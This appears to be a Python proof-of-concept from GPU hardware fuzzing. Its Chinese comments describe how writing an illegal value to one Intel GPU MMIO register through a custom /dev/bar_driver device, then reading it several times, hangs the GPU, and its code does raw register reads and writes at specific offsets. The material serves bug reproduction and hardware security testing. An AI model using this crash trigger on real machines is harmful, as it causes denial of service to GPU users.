#PoC说明：当给这个寄存器写入一次非法数值时，寄存器的值从正常的0x0000_0030先变成0x0000_0000，再变成0xffff_ffff,并且不会再变化，写入正常值也不可以再修改。在这之后，读取若干次该寄存器，显卡宕机。
#在mmio_table里观察该寄存器，发现该寄存器的高12位全为0,当修改这高12位为任意值，可以触发上述宕机。当写入不在mmio_table里的非法任意值，也会触发宕机。
#只写不读不会触发宕机


import os

# 设备驱动
DEVICE = "/dev/bar_driver"

# 测试GPU类型
NVIDIA_GPU = 0
AMD_GPU = 1
INTEL_GPU = 2
MOORE_GPU = 3
HUAWEI_GPU = 4
ILUVATAR_GPU = 5


# @功能：执行测试向量
# @参数：wr_vector 操作码列表（每个测试实例的读写类型，列表元素为字符串，例如 wr_vector=['R','W','W']）
# @参数：width_vector 操作位宽列表（每个测试实例的读写位宽，列表元素为整数，例如 width_vector=[4,4,4]）
# @参数：offset_vector 寄存器偏移列表（每个测试实例的读写地址，列表元素为整数，例如 offset_vector=[0x41000004,0x41000000,0x41000a00]）
# @参数：value_vector 寄存器值列表（每个测试实例的读写内容，列表元素位字节，例如 value_vector=[' ', '\0xABCD', '\0x1234']）
# @参数：DEVICE 设备文件
# @返回：result
def GPU_execute(wr_vector, width_vector, offset_vector, value_vector, DEVICE=DEVICE, ADDRESS_START=0x41000000):
    fd = os.open(DEVICE, os.O_RDWR)

    for i in range(len(wr_vector)):
        offset = offset_vector[i] - ADDRESS_START
        if wr_vector[i] == "R":
            os.lseek(fd, offset, os.SEEK_SET)
            os.read(fd, width_vector[i])
        else:
            os.lseek(fd, offset, os.SEEK_SET)
            os.write(fd, value_vector[i])

    result = os.close(fd)

    return result







if __name__ == '__main__':
    GPU_MODEL = INTEL_GPU

    # wr_vector = ['W']
    # width_vector = [4]
    # offset_vector = [0x41045404]
    # value_vector = [0x01000000]
    #
    # value_vector_bytes = []
    # for i,value in enumerate(value_vector):
    #     value_vector_bytes.append(value.to_bytes(width_vector[i], 'big'))
    #
    # print(value_vector_bytes)
    # # 执行测试向量
    # for _ in range(1):
    #     GPU_execute(wr_vector, width_vector, offset_vector, value_vector_bytes, DEVICE=DEVICE, ADDRESS_START=0x41000000)

    fd = os.open(DEVICE, os.O_RDWR)
    os.lseek(fd, 0x045404, os.SEEK_SET)
    content = os.read(fd,4)
    os.close(fd)
    print(content)

